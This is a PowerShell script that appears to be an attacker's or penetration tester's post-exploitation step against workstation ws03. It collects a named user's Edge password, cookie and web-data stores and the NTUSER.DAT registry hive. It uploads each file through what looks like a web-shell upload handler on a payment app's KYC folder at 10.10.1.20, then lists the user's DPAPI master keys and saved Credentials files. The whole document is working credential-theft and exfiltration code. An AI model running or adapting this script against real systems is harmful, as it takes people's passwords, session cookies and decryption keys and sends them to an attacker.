$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $S='S-1-5-21-2125119760-3374649821-188723107-1120'; $L="C:\Temp\loot\$W"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$pre="C__Users_$U"
$files=@("$L\${pre}_AppData_Local_Microsoft_Edge_User Data_Local State","$L\${pre}_AppData_Local_Microsoft_Edge_User Data_Default_Login Data","$L\${pre}_AppData_Local_Microsoft_Edge_User Data_Default_Login Data For Account","$L\${pre}_AppData_Local_Microsoft_Edge_User Data_Default_Network_Cookies","$L\${pre}_AppData_Local_Microsoft_Edge_User Data_Default_Web Data","$L\NTUSER.DAT")
foreach($f in $files){ if(Test-Path -LiteralPath $f){ $n="i230_$W" + ($f.Substring($L.Length) -replace ' ','_'); Copy-Item -Force -LiteralPath $f -Destination "$P\$n" -EA 0; if(Test-Path "$P\$n"){ $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, "$P\$n") | Out-Null; "UP $((Get-Item "$P\$n").Length) $n" } else { "COPYFAIL $f" } } else { "NOSRC $f" } }
"=== REALPROT"
Get-ChildItem -Force "C:\Users\$U\AppData\Roaming\Microsoft\Protect\$S" -EA 0 | % { "$($_.Length)|$($_.Name)" }
"=== REALCRED"
Get-ChildItem -Force "C:\Users\$U\AppData\Local\Microsoft\Credentials","C:\Users\$U\AppData\Roaming\Microsoft\Credentials" -Recurse -EA 0 | % { "$($_.Length)|$($_.FullName)" }
"=== END"
